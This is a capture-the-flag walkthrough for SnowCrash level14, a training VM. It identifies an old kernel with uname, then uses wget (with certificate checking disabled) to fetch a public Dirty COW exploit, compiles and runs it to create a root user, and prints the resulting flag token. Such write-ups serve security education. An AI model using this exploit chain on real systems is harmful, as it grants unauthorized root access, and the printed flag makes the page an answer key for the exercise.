# Abstract

```console
level14@SnowCrash:~$ cd /tmp
level14@SnowCrash:/tmp$ wget --no-check-certificate https://raw.githubusercontent.com/firefart/dirtycow/master/dirty.c
[...]
level14@SnowCrash:/tmp$ gcc -pthread dirty.c -o dirty -lcrypt
level14@SnowCrash:/tmp$ ./dirty password
[...]
level14@SnowCrash:/tmp$ su firefart
firefart@SnowCrash:~# su flag14
Congratulation. Type getflag to get the key and send it to me the owner of this livecd :)
flag14@SnowCrash:~$ getflag
Check flag.Here is your token : 7QiHafiNa3HVozsaXkawuYrTstxbpABHD8CPnHJ
```

***

# Steps

## Initial indications

```console
level14@SnowCrash:~$ ls -l
total 0
```

```console
level14@SnowCrash:~$ find / -user flag14 -print 2>/dev/null
level14@SnowCrash:~$
```

## Further indications

We can get additional system information with `uname -a`. 

```console
level14@SnowCrash:~$ uname -a
Linux SnowCrash 3.2.0-89-generic-pae #127-Ubuntu SMP Tue Jul 28 09:52:21 UTC 2015 i686 athlon i386 GNU/Linux
```

This reveals the kernel-version and its release, which is `3.2.0-89-generic-pae`. Linux-Kernel-Versions between release `2.6.22` and `4.8.3` have the well known dirty cow vulnerability. 

## Dirty cow exploit

The dirty cow vulnerability is a local privilege escalation bug that exploits a race condition in the kernels memory-management-subsystem. [[1]](https://en.wikipedia.org/wiki/Dirty_COW) We can use this to gain root access on the VM. [[2]](https://www.youtube.com/watch?v=Lj2YRCXCBv8)

First we need to get a program, that is going to create a new user with root privileges for us. [[3]](https://github.com/firefart/dirtycow)

```console
level14@SnowCrash:~$ cd /tmp
level14@SnowCrash:/tmp$ wget --no-check-certificate https://raw.githubusercontent.com/firefart/dirtycow/master/dirty.c
--2023-01-02 11:52:55--  https://raw.githubusercontent.com/firefart/dirtycow/master/dirty.c
Resolving raw.githubusercontent.com (raw.githubusercontent.com)... 2606:50c0:8002::154, 2606:50c0:8001::154, 2606:50c0:8000::154, ...
Connecting to raw.githubusercontent.com (raw.githubusercontent.com)|2606:50c0:8002::154|:443... connected.
WARNING: no certificate subject alternative name matches
	requested host name `raw.githubusercontent.com'.
HTTP request sent, awaiting response... 200 OK
Length: 4815 (4.7K) [text/plain]
Saving to: `dirty.c'

100%[=====================================================================================================>] 4,815       --.-K/s   in 0s

2023-01-02 11:52:55 (61.6 MB/s) - `dirty.c' saved [4815/4815]

```

Then we need to compile our program. 

```console
level14@SnowCrash:/tmp$ gcc -pthread dirty.c -o dirty -lcrypt
```

We run it with the password we want our new user to have as a parameter.

```console
./dirty password
```

***

# Sources

[1] [https://en.wikipedia.org/wiki/Dirty_COW](https://en.wikipedia.org/wiki/Dirty_COW)

[2] [https://www.youtube.com/watch?v=Lj2YRCXCBv8](https://www.youtube.com/watch?v=Lj2YRCXCBv8)

[3] [https://github.com/firefart/dirtycow](https://github.com/firefart/dirtycow)

***

# Appendix